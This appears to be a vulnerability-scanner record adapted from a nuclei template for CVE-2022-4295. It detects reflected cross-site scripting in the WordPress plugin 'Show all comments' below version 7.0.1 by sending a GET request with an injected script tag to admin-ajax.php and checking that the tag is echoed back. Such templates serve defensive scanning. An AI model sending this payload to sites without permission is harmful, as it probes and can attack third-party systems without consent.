# Slot: 2edb5aa0aa1f7df3
## Domain
security/nuclei/medium

## Invariant
Show all comments < 7.0.1 - Cross-Site Scripting

## Context
tags: cve2022, cve, wpscan, wp, wordpress, wp-plugin, xss, show-all-comments-in-one-page, appjetty, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2022/CVE-2022-4295.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?action=sac_post_type_call&post_type=</option><script>alert(document.domain)</script>']

## Gate
- dsl part=body values=['status_code == 200', 'contains(content_type, "text/html")', 'contains(body, "<script>alert(document.domain)</script>")', 'contains(body, "Select </option>")'] cond=and

## Embedding
8P4D6wUE9gXzAgwGCRb4APsFAvkKAwvi6Qv28fzUA/UJ+REIDQHzEg0C9vsB7AsHDQ8K8vwC+/IODe0CBADGFvsW9ff3Afj6CxsICPr6Bvr6CPL3FvQDExkA+dYc/en8GfT2f/IEB+4VA/rn/Aj9/hbl/uAB/RH9BfcKAQQLExwMEAwJBAUG9wIFIPf7+Pvt/CbtAfz/BBjvAfENBQD4BwoG+B7/3wgJBu37+fTg9Pz3ExMM//7uFPn/9fENEvPq7PwAD/3/CegnA/AI8A749vv97f0LBe/96xkYC+8A9JHyBQoH7Ar3DRgfEvnmAwAT9PMG//YH4wn8KBIR+AoC+84QC/gUAAgGCgDoBPYK9PwDB/wEGwH79/XxBA8C8/QFBw7pIAD1Hwb//wzqAvMPEf4KBfkQ8vAUCPHn4+0NAqP9EwztBw7g6wL5F/kC9gsLBAgHAvUqHwYB+g4RCfHwAgECFvn+DgHwCfUC9/YSA/z9CwP+9AIUAez1AAABEh/y

## Metadata
- source: marked
- severity: medium
